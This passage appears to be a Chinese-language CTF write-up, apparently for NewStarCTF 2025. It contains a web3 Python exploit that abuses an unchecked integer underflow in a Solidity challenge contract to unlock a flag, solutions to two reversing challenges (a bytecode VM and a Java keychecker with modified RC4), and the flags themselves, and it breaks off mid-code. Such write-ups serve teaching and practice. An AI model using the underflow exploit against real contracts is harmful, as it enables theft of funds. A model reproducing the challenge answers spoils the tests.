目标是调用 `getFlag()` 获取合约中存储的 flag，调用的条件是将自己的 `unlocked` 状态设置为 true，然后发现它能在 `usePoints` 函数中被修改为 true

solidity

```solidity
1function usePoints(uint256 points) external {
2    // ...
3    if (userSpentPoints[msg.sender] > 1000) {
4        unlocked[msg.sender] = true;
5    }
6    // ...
7}
```

条件是 `userSpentPoints[msg.sender]` 的值大于 1000，然后分析 `userSpentPoints[msg.sender]` 这个变量的行为：

1. 在首次调用 `addPoints` / `usePoints` 时值被设置为 1000
2. 在 `usePoints` 函数中，该变量的值会通过 `userSpentPoints[msg.sender] -= points;` 这行代码被减少

整个合约中 userSpentPoints 的值只会减小不会增加，要怎样才能让它大于 1000 呢？

Solidity 从 0.8.0 开始会默认开启溢出保护，然而在上面的代码中这个保护却被人为关闭了

solidity

```solidity
1unchecked {
2    totalPoints -= points;
3    userSpentPoints[msg.sender] -= points;
4}
```

因此合约存在整数下溢漏洞，只需要在调用 usePoints 时传入的 points 参数大于 userSpentPoints[msg.sender] 的当前值（1000）就会触发下溢

python

```python
1import os
2import json
3from web3 import Web3
4from dotenv import load_dotenv
5
6# --- 1. 配置 ---
7load_dotenv()
8
9NODE_URL = os.getenv("SEPOLIA_RPC_URL")
10PRIVATE_KEY = os.getenv("PRIVATE_KEY")
11
12CONTRACT_ADDRESS = "0xB6748b3B308b382E28438cc72872e2D70369D90b"
13
14# SimpleOverflowVault 合约的 ABI
15ABI = json.loads('''
16[
17    {
18      "type": "constructor",
19      "inputs": [],
20      "stateMutability": "nonpayable"
21    },
22    {
23      "type": "function",
24      "name": "addPoints",
25      "inputs": [
26        {
27          "name": "points",
28          "type": "uint256",
29          "internalType": "uint256"
30        }
31      ],
32      "outputs": [],
33      "stateMutability": "nonpayable"
34    },
35    {
36      "type": "function",
37      "name": "getFlag",
38      "inputs": [],
39      "outputs": [
40        {
41          "name": "",
42          "type": "string",
43          "internalType": "string"
44        }
45      ],
46      "stateMutability": "view"
47    },
48    {
49      "type": "function",
50      "name": "getSpentPoints",
51      "inputs": [],
52      "outputs": [
53        {
54          "name": "",
55          "type": "uint256",
56          "internalType": "uint256"
57        }
58      ],
59      "stateMutability": "view"
60    },
61    {
62      "type": "function",
63      "name": "resetUser",
64      "inputs": [],
65      "outputs": [],
66      "stateMutability": "nonpayable"
67    },
68    {
69      "type": "function",
70      "name": "totalPoints",
71      "inputs": [],
72      "outputs": [
73        {
74          "name": "",
75          "type": "uint256",
76          "internalType": "uint256"
77        }
78      ],
79      "stateMutability": "view"
80    },
81    {
82      "type": "function",
83      "name": "unlocked",
84      "inputs": [
85        {
86          "name": "",
87          "type": "address",
88          "internalType": "address"
89        }
90      ],
91      "outputs": [
92        {
93          "name": "",
94          "type": "bool",
95          "internalType": "bool"
96        }
97      ],
98      "stateMutability": "view"
99    },
100    {
101      "type": "function",
102      "name": "usePoints",
103      "inputs": [
104        {
105          "name": "points",
106          "type": "uint256",
107          "internalType": "uint256"
108        }
109      ],
110      "outputs": [],
111      "stateMutability": "nonpayable"
112    },
113    {
114      "type": "function",
115      "name": "userPoints",
116      "inputs": [
117        {
118          "name": "",
119          "type": "address",
120          "internalType": "address"
121        }
122      ],
123      "outputs": [
124        {
125          "name": "",
126          "type": "uint256",
127          "internalType": "uint256"
128        }
129      ],
130      "stateMutability": "view"
131    }
132]
133''')
134
135# --- 2. 连接到以太坊 ---
136w3 = Web3(Web3.HTTPProvider(NODE_URL))
137
138if not w3.is_connected():
139    print("❌ 连接以太坊节点失败")
140    exit()
141
142print(f"✅ 成功连接到以太坊节点，链 ID: {w3.eth.chain_id}")
143
144# 加载账户
145my_account = w3.eth.account.from_key(PRIVATE_KEY)
146w3.eth.default_account = my_account.address
147print(f"✅ 使用账户地址: {my_account.address}")
148
149# --- 3. 与合约交互 ---
150# 创建合约实例
151contract = w3.eth.contract(address=w3.to_checksum_address(CONTRACT_ADDRESS), abi=ABI)
152
153def send_and_wait_transaction(tx, tx_name="交易"):
154    """一个辅助函数，用于签名、发送交易并等待其完成"""
155    try:
156        # 估算 gas
157        tx['gas'] = w3.eth.estimate_gas(tx)
158        print(f"  估算 Gas: {tx['gas']}")
159    except Exception as e:
160        print(f"  Gas 估算失败，使用默认值 200000。错误: {e}")
161        tx['gas'] = 200000
162
163    signed_tx = w3.eth.account.sign_transaction(tx, private_key=PRIVATE_KEY)
164    tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
165    print(f"  {tx_name} 已发送, 哈希: {tx_hash.hex()}")
166    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=120)
167    print(f"  {tx_name} 已确认, 区块号: {receipt.blockNumber}")
168    return receipt
169
170# --- 4. 执行攻击 ---
171try:
172    # --- 步骤 1: 查看初始状态 ---
173    print("\n[步骤 1] 查看初始状态")
174    is_unlocked_before = contract.functions.unlocked(my_account.address).call()
175    user_points_before = contract.functions.userPoints(my_account.address).call()
176    spent_points_before = contract.functions.getSpentPoints().call()
177
178    print(f"  Vault 是否解锁: {is_unlocked_before}")
179    print(f"  当前用户积分: {user_points_before}")
180    print(f"  当前已花费积分 (逻辑值): {spent_points_before}")
181
182    if is_unlocked_before:
183        print("\n✅ Vault 已经解锁，尝试直接获取 Flag...")
184        flag = contract.functions.getFlag().call()
185        print(f"  🚩 成功获取 Flag: {flag}")
186        exit()
187
188    # --- 步骤 2: 获取足够的积分 ---
189    # 为了触发下溢，我们需要花费比 getSpentPoints() (初始为1000) 更多的积分
190    # 同时，我们必须拥有这么多积分才能通过 require 检查
191    points_needed = spent_points_before + 1
192    print(f"\n[步骤 2] 调用 addPoints() 获取 {points_needed} 积分")
193
194    add_points_tx = contract.functions.addPoints(points_needed).build_transaction({
195        'from': my_account.address,
196        'nonce': w3.eth.get_transaction_count(my_account.address),
197        'maxFeePerGas': w3.to_wei('2.5', 'gwei'),
198        'maxPriorityFeePerGas': w3.to_wei('2', 'gwei')
199    })
200
201    send_and_wait_transaction(add_points_tx, "addPoints 调用")
202
203    # 验证积分是否已添加
204    user_points_after_add = contract.functions.userPoints(my_account.address).call()
205    print(f"  添加后用户积分: {user_points_after_add}")
206    if user_points_after_add < points_needed:
207        print("❌ 添加积分失败，退出。")
208        exit()
209
210    # --- 步骤 3: 触发整数下溢 ---
211    print(f"\n[步骤 3] 调用 usePoints() 花费 {points_needed} 积分以触发下溢")
212
213    use_points_tx = contract.functions.usePoints(points_needed).build_transaction({
214        'from': my_account.address,
215        'nonce': w3.eth.get_transaction_count(my_account.address),
216        'maxFeePerGas': w3.to_wei('2.5', 'gwei'),
217        'maxPriorityFeePerGas': w3.to_wei('2', 'gwei')
218    })
219
220    send_and_wait_transaction(use_points_tx, "usePoints 调用")
221
222    # --- 步骤 4: 验证结果并获取 Flag ---
223    print("\n[步骤 4] 验证攻击结果并获取 Flag")
224
225    # 检查状态
226    is_unlocked_after = contract.functions.unlocked(my_account.address).call()
227    spent_points_after = contract.functions.getSpentPoints().call()
228
229    print(f"  攻击后 Vault 是否解锁: {is_unlocked_after}")
230    print(f"  攻击后已花费积分 (下溢后的值): {spent_points_after}")
231
232    if is_unlocked_after:
233        # 调用 getFlag()
234        flag = contract.functions.getFlag().call()
235        print(f"\n🚩 {flag}")
236    else:
237        print("\n❌ 攻击失败")
238
239except Exception as e:
240    print(f"\n发生错误: {e}")
```

#### FLAG

flag

```
🚩flag{Good_NewStar2025_Byeeeee!}
```

## Reverse

### 天才的“认证”

#### Challenge

> “我把空间站的防御系统拿来做了个小玩具。如果你能破解它，就来主控室找我。要是连这点事都办不到，就别来烦我了，笨蛋。”
> 【难度：中等】

#### Solution

解包+反编译得到：

python

```python
1# Decompiled with PyLingual (https://pylingual.io)
2# Internal filename: chall.py
3# Bytecode version: 3.8.0rc1+ (3413)
4# Source timestamp: 1970-01-01 00:00:00 UTC (0)
5
6class TinyVM:
7
8    def __init__(self, bytecode, user_input):
9        self.bytecode = bytecode
10        self.user_input = user_input
11        self.mem = [0] * 100
12        self.ip = 0
13        self.stack = []
14        self.f = False
15        self.halted = False
16        for i, char_code in enumerate(self.user_input):
17            self.mem[16 + i] = char_code
18
19    def push(self, value):
20        self.stack.append(value & 255)
21
22    def pop(self):
23        return self.stack.pop() if self.stack else 0
24
25    def run(self):
26        while not self.halted and self.ip < len(self.bytecode):
27            opcode = self.bytecode[self.ip]
28            self.ip += 1
29            if opcode == 1:
30                self.push(self.bytecode[self.ip])
31                self.ip += 1
32            elif opcode == 2:
33                self.push(self.mem[self.bytecode[self.ip]])
34                self.ip += 1
35            elif opcode == 3:
36                self.mem[self.bytecode[self.ip]] = self.pop()
37                self.ip += 1
38            elif opcode == 4:
39                self.push(self.pop() + self.pop())
40            elif opcode == 5:
41                self.push(self.pop() ^ self.pop())
42            elif opcode == 6:
43                n, v = (self.pop(), self.pop())
44                self.push(v << n)
45            elif opcode == 7:
46                n, v = (self.pop(), self.pop())
47                self.push(v >> n)
48            elif opcode == 8:
49                self.push(self.pop() | self.pop())
50            elif opcode == 9:
51                self.f = self.pop() == self.pop()
52            elif opcode in [10, 11, 12]:
53                offset = self.bytecode[self.ip]
54                self.ip += 1
55                should_jump = opcode == 12 or (opcode == 10 and (not self.f)) or (opcode == 11 and self.f)
56                if should_jump:
57                    if offset > 127:
58                        offset -= 256
59                    self.ip += offset
60            elif opcode == 13:
61                self.push(len(self.user_input))
62            elif opcode == 14:
63                addr = self.pop()
64                self.push(self.mem[addr])
65            elif opcode == 15:
66                addr = self.pop()
67                val = self.pop()
68                self.mem[addr] = val
69            elif opcode == 255:
70                self.halted = True
71            else:
72                self.halted = True
73        return bool(self.pop())
74
75def check_flag(s):
76    BYTECODE = b'\x01i\x032\x011\x033\x01A\x034\x01\t\x035\x01\xa1\x036\x01`\x037\x01\xa1\x038\x01\x81\x039\x011\x03:\x019\x03;\x01\x8b\x03<\x01!\x03=\x01\xd1\x03>\x019\x03?\x01 \x03@\x01\xb1\x03A\x01\xf9\x03B\x01\xd9\x03C\x01q\x03D\x01f\x03E\x01\x18\x03F\x01\x99\x03G\x01V\x03H\x01\xe9\x03I\x01q\x03J\x010\x03K\x01V\x03L\x018\x03M\x01\xa1\x03N\x01\xab\x03O\x01\x86\x03P\r\x01\x1f\t\n=\x01K\x03\x02\x01\x00\x03\x00\x02\x00\x01\x1f\t\x0b+\x01\x10\x02\x00\x04\x0e\x02\x00\x04\x02\x02\x05\x03\x01\x02\x01\x01\x03\x06\x02\x01\x01\x05\x07\x08\x012\x02\x00\x04\x0e\t\n\x0c\x02\x00\x01\x01\x04\x03\x00\x0c\xce\x01\x01\xff\x01\x00\xff'
77    vm = TinyVM(BYTECODE, s.encode('utf-8'))
78    return vm.run()
79
80def main():
81    print('「欢迎，开拓者。这里是一个被星核污染的赛博空间。」')
82    print('「检测到未知访问者...」机械女声响起，像是黑塔空间站的自动防御系统')
83    print('「哼，又一个被星核吸引来的家伙。想通过验证？先证明你不是个笨蛋吧。」——某位不愿透露姓名的天才俱乐部成员留言')
84    try:
85        user_flag = input('请输入正确的星核密语：')
86        if check_flag(user_flag):
87            print('\n「...有意思的访客。」空间站的灯光突然变成柔和的蓝色')
88            print('「访问权限已授予。」黑塔的全息影像优雅地行了一礼')
89            print(f'「这是你要的星核密钥：{user_flag}。不过要小心，它比你想象的要危险得多...」')
90            print('「警告：检测到异常数据流...系统正在隔离污染区域...」')
91            print('✅ 验证通过！螺丝咕姆的虚拟助手从控制台浮现：「建议您立即备份数据」✅')
92        else:
93            print('\n❌ 错误！空间站的防御炮台突然转向你 ❌')
94            print('「哈！果然是个笨蛋~」——来自某位正通过监控看戏的少女声音')
95            print("「建议：下次试试输入'黑塔女士天下第一'？」——系统自动生成的恶意提示")
96    except Exception as e:
97        print(f'\n[!] 星核能量不稳定！虚拟空间发生异常: {e}')
98        print('「这种情况...难道是记忆星神的力量？」')
99if __name__ == '__main__':
100    main()
```

**1. 分析 `TinyVM` 虚拟机**

首先，我们需要理解虚拟机的指令集。通过阅读`TinyVM.run`方法的`if/elif`分支，我们可以解析出每个操作码（opcode）的功能：

- `self.mem`: 一个大小为100的内存数组。
- `self.user_input`: 用户的输入（flag），被加载到内存的 `mem[16]` 到 `mem[16 + len(input) - 1]` 位置。
- `self.stack`: 用于计算的栈。
- `self.ip`: 指令指针，指向当前要执行的字节码。
- `self.f`: 一个布尔标志位，用于条件跳转。

**指令集 (ISA):**

- `0x01 (1)`: `push imm` - 将紧随其后的立即数压栈。
- `0x02 (2)`: `push mem[imm]` - 将内存中`mem[立即数]`的值压栈。
- `0x03 (3)`: `pop mem[imm]` - 弹出一个值并存入`mem[立即数]`。
- `0x04 (4)`: `add` - 弹出两个值，相加后结果压栈。
- `0x05 (5)`: `xor` - 弹出两个值，异或后结果压栈。
- `0x06 (6)`: `shl` - 弹出`n`和`v`，将`v << n`的结果压栈。
- `0x07 (7)`: `shr` - 弹出`n`和`v`，将`v >> n`的结果压栈。
- `0x08 (8)`: `or` - 弹出两个值，或运算后结果压栈。
- `0x09 (9)`: `cmp` - 弹出两个值，如果相等，`self.f`设为`True`，否则为`False`。
- `0x0a (10)`: `jne` - 如果`self.f`为`False`，则进行跳转。
- `0x0b (11)`: `je` - 如果`self.f`为`True`，则进行跳转。
- `0x0c (12)`: `jmp` - 无条件跳转。
- `0x0d (13)`: `push len` - 将用户输入的长度压栈。
- `0x0e (14)`: `push mem[pop]` - 弹出一个地址，将`mem[地址]`的值压栈。
- `0x0f (15)`: `pop mem[pop]` - 弹出值和地址，将值存入`mem[地址]`。
- `0xff (255)`: `halt` - 停止虚拟机。

**2. 分析字节码 (`BYTECODE`)**

字节码是虚拟机的程序，我们需要反汇编它来理解其逻辑。

**2.1 初始化阶段**

字节码的前半部分是一系列`push imm`和`pop mem[imm]`指令，用于在内存中初始化一些数据。
`b'\x01i\x032\x011\x033...'`

- `\x01i\x032` -> `push 'i'`, `mem[50] = pop()` -> `mem[50] = 105`
- `\x011\x033` -> `push '1'`, `mem[51] = pop()` -> `mem[51] = 49`
  …以此类推，它将一个31字节的数组存储在`mem[50]`到`mem[80]`。这个数组是加密/变换后的正确flag，我们称之为 `expected_data`。

**2.2 检查输入长度**

- `\r` (`0x0d`): `push len(user_input)`
- `\x01\x1f`: `push 31`
- `\t` (`0x09`): `cmp` - 比较栈顶两个值，即`len(user_input)`和`31`。
- `\n=` (`0x0a`, `0x3d`): `jne 61` - 如果不相等（`f`为`False`），则向前跳转61字节到失败处理逻辑。
  **结论1：Flag的长度必须是31。**

**2.3 主循环与加密算法**

接下来是一个循环，它逐个处理我们输入的字符。

- `\x01K\x03\x02`: `push 'K'`, `mem[2] = pop()` -> `mem[2]` 存储了密钥 `K` (ASCII 75)。
- `\x01\x00\x03\x00`: `push 0`, `mem[0] = pop()` -> `mem[0]` 用作循环计数器 `i`，初值为0。

循环体内的逻辑（伪代码）：

text

```
1// for i from 0 to 30:
2  input_char = mem[16 + i]          // 获取用户输入的第i个字符
3  key = mem[2]                      // 获取密钥 'K' (75)
4  transformed_char = (input_char + i) ^ key // 核心变换
5  // 下面这部分是8位循环右移 (ROR) 5位
6  ror_part1 = transformed_char >> 5
7  ror_part2 = transformed_char << 3
8  final_char = ror_part1 | ror_part2
9
10  expected_char = mem[50 + i]       // 获取预置的正确结果
11 if final_char != expected_char:
12     jump to failure               // 如果不匹配，则验证失败
13 i = i + 1                         // 计数器+1
14 jump to loop start                // 继续循环
```

如果循环成功完成（`i`达到31），程序会跳转到成功路径，将`1`压栈并停止，`check_flag`返回`True`。否则，会跳转到失败路径，将`0`压栈并停止。

**3. 逆向算法并求解**

现在我们知道了加密过程，只需将其逆向操作即可得到原始的flag字符。

**正向过程:**
`expected_char = ROR_5 ( (input_char + i) ^ key )`

**逆向过程:**

1. **逆向循环右移 (ROR_5):** 循环右移5位的逆操作是**循环左移 (ROL_5)** 5位。对于一个8位字节 `x`，`ROL(x, 5)` 等于 `((x << 5) | (x >> 3)) & 0xFF`。
   `transformed_char = ROL_5(expected_char)`
2. **逆向异或 (XOR):** 异或的逆操作是其本身。
   `input_char + i = transformed_char ^ key`
3. **逆向加法:** 加法的逆操作是减法。
   `input_char = (transformed_char ^ key) - i`

我们需要对 `expected_data` 中的每个字节执行这个逆向过程。

python

```python
1BYTECODE = b'\x01i\x032\x011\x033\x01A\x034\x01\t\x035\x01\xa1\x036\x01`\x037\x01\xa1\x038\x01\x81\x039\x011\x03:\x019\x03;\x01\x8b\x03<\x01!\x03=\x01\xd1\x03>\x019\x03?\x01 \x03@\x01\xb1\x03A\x01\xf9\x03B\x01\xd9\x03C\x01q\x03D\x01f\x03E\x01\x18\x03F\x01\x99\x03G\x01V\x03H\x01\xe9\x03I\x01q\x03J\x010\x03K\x01V\x03L\x018\x03M\x01\xa1\x03N\x01\xab\x03O\x01\x86\x03P\r\x01\x1f\t\n=\x01K\x03\x02\x01\x00\x03\x00\x02\x00\x01\x1f\t\x0b+\x01\x10\x02\x00\x04\x0e\x02\x00\x04\x02\x02\x05\x03\x01\x02\x01\x01\x03\x06\x02\x01\x01\x05\x07\x08\x012\x02\x00\x04\x0e\t\n\x0c\x02\x00\x01\x01\x04\x03\x00\x0c\xce\x01\x01\xff\x01\x00\xff'
2
3simulated_mem = {}
4ip = 0 # 指令指针
5
6# 循环解析字节码开头的'push imm; pop mem[imm]'序列
7while ip + 3 < len(BYTECODE):
8    # 模式: \x01 <value> \x03 <address>
9    if BYTECODE[ip] == 1 and BYTECODE[ip + 2] == 3:
10        value = BYTECODE[ip + 1]
11        address = BYTECODE[ip + 3]
12        simulated_mem[address] = value
13        ip += 4
14    else:
15        # 初始化序列结束
16        break
17
18# 从模拟内存中提取加密后的数据 (位于 mem[50] 到 mem[80])
19# 地址 50 是 ASCII '2'，地址 80 是 ASCII 'P'
20expected_data = [simulated_mem[addr] for addr in range(50, 81)]
21
22# 提取密钥。密钥被存入 mem[2]
23# 寻找 'pop mem[2]' 指令 (opcode 3, address 2)
24# 该指令序列为 \x01 <key> \x03 \x02
25key_write_pattern = b'\x03\x02'
26# 从初始化结束的位置开始搜索，确保找到的是正确的指令
27key_write_pos = BYTECODE.find(key_write_pattern, ip)
28
29if key_write_pos != -1:
30    # 密钥值位于 'push' 指令和 'pop' 指令之间，即 `key_write_pos - 1` 的位置
31    key = BYTECODE[key_write_pos - 1]
32    print(f"[*] 成功提取密钥: '{chr(key)}' (ASCII: {key})")
33
34flag_length = len(expected_data)
35flag_chars = []
36
37for i in range(flag_length):
38    expected_char = expected_data[i]
39
40    # 1. 逆向 ROR_5 操作 -> ROL_5 (8位循环左移5位)
41    # ROL(x, 5) = ((x << 5) | (x >> 3)) & 0xFF
42    transformed_char = ((expected_char << 5) | (expected_char >> 3)) & 0xFF
43
44    # 2. 逆向 XOR 操作 (异或的逆运算是其本身)
45    temp_val = transformed_char ^ key
46
47    # 3. 逆向加法操作 -> 减法
48    # 使用 (val - i) & 0xFF 来处理字节运算中的负数回绕
49    original_char_code = (temp_val - i) & 0xFF
50
51    # 将解密出的字符编码添加到列表中
52    flag_chars.append(chr(original_char_code))
53
54# 组合所有字符得到最终的 flag
55flag = "".join(flag_chars)
56
57print(flag)
```

#### FLAG

flag

```
🚩flag{Bytec0de_And_St4ck_M4g1c!}
```

### Jvav Master

#### Challenge

> ——“你会Java吗？”
> ——“我会Jvav啊”
> 【难度：中等】

#### Solution

好眼熟的题呀，在哪里见过呢？[CTF+Binary-[Re挑战题]-JvavMaster[Score5] | CTF+](https://www.ctfplus.cn/problem-detail/1942122918846664704/description)，还有[我当时的WP](https://www.ctfplus.cn/274/discussion-detail)

参考文章：[GUI—— 从的可执行exe文件中提取jar包并反编译成Java - 知乎](https://zhuanlan.zhihu.com/p/683072310)

下载 [JD-GUI](https://github.com/java-decompiler/jd-gui/releases/download/v1.6.6/jd-gui-windows-1.6.6.zip)

`🪟` + `R` 输入 `%temp%`，按时间降序，运行程序后刷新打开刚刚冒出来的文件夹

把文件夹里的 `jvav.jar` 拖到 `jd-gui` 进行反编译

![NewStarCTF2025-16](./images/17.webp)

能看到 `Main` ， `KeyChecker` ， `FlagChecker` ， `RC4` 这四个类

主逻辑在 `Main` 类中，流程如下：

1. 提示用户输入 `key`
2. 调用 `KeyChecker.checkKey()` 验证 `key` 的正确性
3. 如果 `key` 正确，则提示用户输入 `flag`
4. 调用 `RC4.encrypt()` 使用 `key` 加密输入的 `flag`
5. 调用 `FlagChecker.Checker()` 验证加密后的数据
6. 如果验证通过就输出 “right flag!”

因此流程是：逆 `KeyChecker` 算出正确的 `key` -> 逆 `FlagChecker` 推出 RC4 加密后的数据 -> 逆 `RC4` ，用第一步得到的 `key` 解密第二步得到的数据，恢复出原始 `flag`

**逆向 KeyChecker：**

`KeyChecker` 类中的 `checkKey` 方法是关键，它通过一个嵌套循环来验证长度为 22 的 `key`

java

```java
1for (int i = 0; i < 22; i++) {
2    long sum = 0L;
3    int mask_i = MASK[i] & 0xFF;
4    for (int j = i; j < 22; j++) {
5        int mask_j = MASK[j] & 0xFF;
6        int key_j = key[j] & 0xFF;
7        int xor = (key_j ^ mask_i) & 0xFF;
8        sum += xor * mask_j;
9    }
10    if (sum != TARGET[i])
11        return false;
12}
```

代码设置了 22 个方程，如果我们从 `i = 21` 倒序分析会发现：

- 当 `i = 21` 时，内层循环只有 `j = 21`，方程中只包含一个未知数 `key[21]`
- 当 `i = 20` 时，内层循环 `j` 遍历 20 和 21，方程包含 `key[20]` 和 `key[21]`，由于 `key[21]` 已知，我们也能解出 `key[20]`

以此类推，这是一个可以从后向前依次求解的方程组，将这 22 个方程构建成约束模型让求解器找出满足所有条件的 `key`

**逆向 FlagChecker：**

`FlagChecker` 实现了一个小型虚拟机，它对长度为 48 的字节数组 `data`（即加密后的 flag）执行一系列操作：

- 指令获取：`Checker` 函数通过一个确定性的伪随机数生成器 `random(i)` 来获取指令，这意味着只要 `i` 的顺序不变的话指令序列就是固定的
- 指令集：`ADD`, `SUB`, `XOR`, `ROL` (循环左移), `ROR` (循环右移)
- 验证：VM 中还有一种特殊的 `CHECK` 操作（opcode 204），它并不修改数据，而是断言在所有变换结束后，`data` 数组中某个位置的值必须等于一个给定的参数

目标是找出能够通过所有 `CHECK` 操作的初始 `data` 数组，采用符号执行的思想解题：

1. 将初始的 48 字节 `data` 数组视为 48 个未知的符号变量
2. 正向模拟 VM 的执行过程，对这些符号变量进行变换得到一系列复杂的符号表达式
3. 当遇到 `CHECK` 指令时添加一个约束：`data[idx]` 对应的符号表达式必须等于 `param`
4. 将所有约束交给求解器即可计算出能满足所有最终条件的初始 `data` 数组的值

**逆向 RC4：**

`RC4` 类实现了一个魔改的 RC4 算法，与标准 RC4 相比区别在于：

1. S-Box 初始化：`box[i] = 255 - i ^ 0x83`
2. KSA 密钥调度：`key[(j + 72) % key.length]`
3. 加解密操作：`output[k] = (byte)(plaintext[k] + box[index] ^ 0x77)`

从加密公式 `ciphertext = (plaintext + keystream) ^ 0x77` 可以推导出解密公式 `plaintext = ((ciphertext ^ 0x77) - keystream)`，其中 `keystream` 就是 `box[index]`

由于 KSA 和 PRGA 过程是确定性的，只要有正确的 `key` 就能生成完全相同的密钥流，从而完成解密

exp如下：

python

```python
1from ctypes import c_int32
2from z3 import *
3
4def solve_KeyChecker():
5
6    MASK = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
7    TARGET = [
8        107655, 99322, 95708, 87877, 85730, 80988, 72416, 76077, 74252, 70300,
9        68724, 68020, 63439, 53540, 51340, 42431, 37382, 28611, 25737, 18364,
10        9711, 9030
11    ]
12
13    solver = Solver()
14
15    # Define 22 unknown 8-bit variables for the key
16    key_vars = [BitVec(f'k_{i}', 8) for i in range(22)]
17
18    # Add constraints based on the checkKey logic
19    for i in range(22):
20        # Use a 64-bit vector for the sum to avoid overflow, matching Java's long
21        current_sum = BitVecVal(0, 64)
22        mask_i = BitVecVal(MASK[i], 8)
23
24        for j in range(i, 22):
25            mask_j = BitVecVal(MASK[j], 8)
26            key_j = key_vars[j]
27
28            xor_val = key_j ^ mask_i
29
30            # Zero-extend 8-bit values to 64-bit before multiplication
31            term = ZeroExt(56, xor_val) * ZeroExt(56, mask_j)
32            current_sum += term
33
34        # Add the final constraint for this iteration
35        solver.add(current_sum == TARGET[i])
36
37    # Check if the constraints are satisfiable
38    if solver.check() == sat:
39        model = solver.model()
40        key_bytes = bytearray(22)
41        for i in range(22):
42            key_bytes[i] = model[key_vars[i]].as_long()
43
44        final_key = bytes(key_bytes)
45        print(f"[*] Found Key: {final_key.decode()}")
46        return final_key
47    else:
48        print("[-] Key not found. Constraints are unsatisfiable.")
49        return None
50
51def solve_FlagChecker():
52    def to_signed_32(n):
53        return c_int32(n).value
54    def random_gen(seed):
55        x = seed; x ^= to_signed_32(x << 19) & 0xF8DC19A1; x ^= (x >> 1 if x >= 0 else (x + 0x100000000) >> 1) | 0x1C024A0F; x = to_signed_32(x); x ^= to_signed_32(x << 9) ^ 0x278C9AD2; x = to_signed_32(x); x ^= (x >> 8 if x >= 0 else (x + 0x100000000) >> 8) & 0xCB239A92; x = to_signed_32(x); x ^= to_signed_32(x << 10) | 0x327A9FBA; x = to_signed_32(x); return to_signed_32(x ^ 0x234B4A91)
56    instructions_map = {37533589: (204, 2, 225), 37535633: (5, 21, 5), 45963077: (5, 12, 3), 45965121: (4, 36, 2), 54359925: (3, 17, 129), 54361969: (3, 46, 26), 62691237: (1, 37, 235), 62693281: (3, 9, 112), 104609749: (1, 23, 127), 104611793: (204, 14, 166), 113104645: (1, 29, 96), 113106689: (204, 40, 148), 121501493: (204, 5, 92), 121503537: (4, 25, 7), 129767397: (204, 43, 68), 129769441: (204, 1, 98), 439399826: (3, 38, 94), 439401878: (3, 2, 213), 447829314: (2, 42, 221), 447831366: (1, 28, 54), 456226162: (1, 25, 229), 456228214: (1, 24, 74), 464557474: (5, 33, 7), 464559526: (1, 30, 15), 506475986: (1, 14, 209), 506478038: (5, 38, 7), 514970882: (4, 40, 4), 514972934: (204, 16, 51), 523367730: (204, 26, 75), 523369782: (1, 5, 244), 531633634: (3, 1, 33), 531635686: (5, 43, 1), 707277212: (204, 12, 239), 707279256: (2, 16, 88), 715772236: (5, 44, 1), 715774280: (2, 45, 156), 724169084: (4, 39, 5), 724171128: (2, 16, 34), 732434860: (3, 24, 146), 732436904: (5, 31, 7), 774418908: (5, 8, 4), 774420952: (4, 22, 2), 782848268: (5, 47, 6), 782850312: (204, 33, 57), 791245116: (3, 45, 118), 791247160: (3, 44, 32), 841233307: (3, 6, 232), 841235359: (1, 27, 119), 849728331: (1, 16, 175), 849730383: (5, 10, 3), 858125179: (4, 1, 1), 858127231: (1, 37, 237), 866390955: (3, 3, 185), 866393007: (204, 24, 21), 908375003: (204, 22, 174), 908377055: (204, 8, 221), 916804363: (3, 3, 21), 916806415: (204, 47, 87), 925201211: (1, 11, 27), 925203263: (4, 10, 5), 1113376653: (3, 18, 55), 1113378697: (5, 43, 1), 1121789789: (1, 26, 14), 1121791833: (5, 29, 1), 1130170221: (4, 45, 6), 1130172265: (3, 2, 56), 1138550717: (3, 24, 65), 1138552761: (204, 19, 218), 1180452813: (204, 29, 40), 1180454857: (204, 44, 197), 1188931357: (3, 4, 108), 1188933401: (204, 13, 214), 1197311789: (4, 21, 5), 1197313833: (4, 14, 1), 1205626877: (204, 28, 55), 1205628921: (204, 39, 165), 1515242890: (2, 19, 89), 1515244942: (2, 20, 212), 1523656026: (2, 1, 178), 1523658078: (3, 46, 60), 1532036458: (5, 30, 4), 1532038510: (4, 43, 4), 1540416954: (3, 19, 211), 1540419006: (3, 40, 236), 1582319050: (1, 44, 235), 1582321102: (2, 29, 238), 1590797594: (4, 13, 3), 1590799646: (204, 20, 1), 1599178026: (204, 32, 171), 1599180078: (204, 6, 241), 1607493114: (4, 39, 7), 1607495166: (3, 28, 242), 1783120260: (2, 38, 20), 1783122304: (4, 47, 5), 1791598932: (3, 18, 234), 1791600976: (2, 3, 32), 1799979364: (5, 32, 3), 1799981408: (5, 42, 3), 1808294324: (5, 41, 1), 1808296368: (4, 10, 7), 1850261956: (3, 34, 151), 1850264000: (4, 0, 3), 1858674964: (1, 47, 208), 1858677008: (2, 11, 45), 1867055396: (2, 7, 12), 1867057440: (5, 31, 6), 1875436020: (-1, 0, 0), 1917076355: (1, 23, 85), 1917078407: (4, 26, 3), 1925555027: (4, 17, 7), 1925557079: (4, 21, 2), 1933935459: (2, 13, 228), 1933937511: (4, 30, 7), 1942250419: (4, 18, 6), 1942252471: (4, 20, 6), 1984218051: (2, 30, 217), 1984220103: (204, 34, 144), 1992631059: (204, 11, 49), 1992633111: (1, 11, 84), 2001011491: (4, 37, 5), 2001013543: (2, 14, 97), -2105780347: (4, 23, 5), -2105778303: (5, 12, 4), -2097301675: (1, 41, 180), -2097299631: (2, 33, 121), -2088921243: (1, 32, 47), -2088919199: (5, 8, 6), -2080606283: (2, 3, 159), -2080604239: (204, 41, 53), -2038638651: (204, 7, 128), -2038636607: (5, 8, 5), -2030225643: (204, 37, 4), -2030223599: (3, 9, 82), -2021845211: (4, 36, 2), -2021843167: (204, 46, 51), -1703914110: (2, 0, 27), -1703912058: (3, 17, 103), -1695435438: (3, 24, 159), -1695433386: (4, 21, 5), -1687055006: (4, 5, 7), -1687052954: (5, 12, 3), -1678740046: (3, 41, 157), -1678737994: (1, 29, 140), -1636772414: (204, 30, 249), -1636770362: (2, 7, 30), -1628359406: (4, 1, 1), -1628357354: (2, 37, 139), -1619978974: (2, 46, 153), -1619976922: (4, 40, 1), -1435971188: (5, 19, 4), -1435969144: (1, 22, 172), -1427558052: (5, 19, 4), -1427556008: (3, 13, 188), -1419177620: (2, 41, 133), 